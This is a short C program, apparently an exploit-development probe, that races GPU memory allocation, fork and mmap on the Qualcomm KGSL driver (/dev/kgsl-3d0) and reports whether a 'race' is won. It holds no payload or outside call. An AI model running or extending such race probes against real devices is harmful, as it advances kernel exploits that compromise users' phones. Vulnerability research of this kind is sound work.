/* Disposable diagnostic probe for GOAL 025 — original code, no device identifiers. */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/wait.h>

struct kgsl_gpumem_alloc_id {
    unsigned int id;
    unsigned int flags;
    unsigned long size;
    unsigned long mmapsize;
    unsigned long gpuaddr;
    unsigned long __pad[2];
};

struct kgsl_gpumem_free_id {
    unsigned int id;
    unsigned int pad;
};

#define IOCTL_KGSL_GPUMEM_ALLOC_ID 0xc0300934UL
#define IOCTL_KGSL_GPUMEM_FREE_ID  0x40080935UL

#define ITERS 128

int main(void) {
    const char *dev = "/dev/kgsl-3d0";
    const unsigned long pg = 4096;
    int fd;
    int wins = 0;

    setvbuf(stdout, NULL, _IONBF, 0);

    fd = open(dev, O_RDWR | O_CLOEXEC);
    printf("open_rc=%d\n", fd);
    if (fd < 0) {
        printf("open_errno=%d\n", errno);
        return 1;
    }

    for (int it = 0; it < ITERS; it++) {
        struct kgsl_gpumem_alloc_id req;
        struct kgsl_gpumem_free_id fre;
        off_t off;
        long len;
        void *m1;
        void *m2;
        pid_t p;
        int st = 0;
        int rc;
        int ok2;

        memset(&req, 0, sizeof(req));
        req.size = pg;
        rc = ioctl(fd, IOCTL_KGSL_GPUMEM_ALLOC_ID, &req);
        if (rc != 0) {
            printf("iter%d alloc_rc=%d errno=%d\n", it, rc, errno);
            break;
        }

        off = (off_t)req.id << 12;
        len = (long)(req.mmapsize ? req.mmapsize : pg);

        m1 = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_SHARED, fd, off);
        if (m1 == MAP_FAILED) {
            printf("iter%d mmap1_errno=%d\n", it, errno);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        p = fork();
        if (p < 0) {
            printf("iter%d fork_errno=%d\n", it, errno);
            munmap(m1, len);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        if (p == 0) {
            munmap(m1, len);
            close(fd);
            _exit(0);
        }

        m2 = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_SHARED, fd, off);
        ok2 = (m2 != MAP_FAILED);
        printf("iter%d mmap2=%d errno=%d\n", it, ok2 ? 1 : -1, ok2 ? 0 : errno);
        if (ok2) {
            wins++;
            printf("race_won iter=%d\n", it);
        }

        if (m2 != MAP_FAILED) {
            munmap(m2, len);
        }
        munmap(m1, len);
        waitpid(p, &st, 0);

        memset(&fre, 0, sizeof(fre));
        fre.id = req.id;
        ioctl(fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);

        if (ok2) {
            break;
        }
    }

    printf("wins=%d\n", wins);
    close(fd);
    return 0;
}
